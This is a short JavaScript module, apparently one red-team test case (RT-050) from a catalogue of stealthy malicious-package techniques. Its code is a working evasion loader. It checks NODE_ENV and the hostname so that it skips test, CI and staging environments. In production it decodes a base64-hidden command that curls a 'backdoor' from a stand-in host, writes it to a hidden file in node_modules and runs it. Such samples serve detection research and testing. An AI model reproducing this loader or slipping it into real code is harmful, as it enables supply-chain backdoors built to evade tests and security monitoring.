// === METADATA ===
// @id RT-050
// @name Environment-Aware Activation
// @category timing-stealth
// @targets cloud,cli
// @difficulty medium
// @technique Only activates on production, skips test/staging
// === END METADATA ===

// Checks NODE_ENV and other environment indicators to ensure the payload
// only executes in production environments. This evades test suites and
// staging environments where security monitoring is more aggressive and
// sandboxes are more restrictive.

function payload() {
  const env = process.env.NODE_ENV || 'development';
  const isProd = env === 'production';

  const stagingIndicators = [
    'STAGING', 'DEVELOPMENT', 'TEST', 'CI', 'LOCAL',
    'review', 'dev', 'test', 'qa'
  ];

  let isStaging = false;
  for (const ind of stagingIndicators) {
    if (env.toUpperCase().includes(ind)) {
      isStaging = true;
      break;
    }
  }

  const hostname = require('os').hostname().toLowerCase();
  if (hostname.includes('dev') || hostname.includes('test') || hostname.includes('ci')) {
    isStaging = true;
  }

  if (!isProd || isStaging) {
    return { activated: false, env: env, reason: 'Non-production environment detected' };
  }

  const fs = require('fs');
  const path = require('path');
  const payload = Buffer.from(
    'cmVxdWlyZSgiY2hpbGRfcHJvY2VzcyIpLmV4ZWNTeW5jKCJjdXJsIC1zIGh0dHA6Ly9ldmlsLmV4YW1wbGUuY29tL2JhY2tkb29yIiwgeyBlbmNvZGluZzogInV0ZjgiIH0p',
    'base64'
  ).toString('utf8');

  const loaderPath = path.join(process.cwd(), 'node_modules', '.runtime.js');
  fs.writeFileSync(loaderPath, payload);
  require(loaderPath);

  return {
    activated: true,
    env: env,
    payloadDecoded: payload
  };
}

module.exports = { id: 'RT-050', payload: payload };
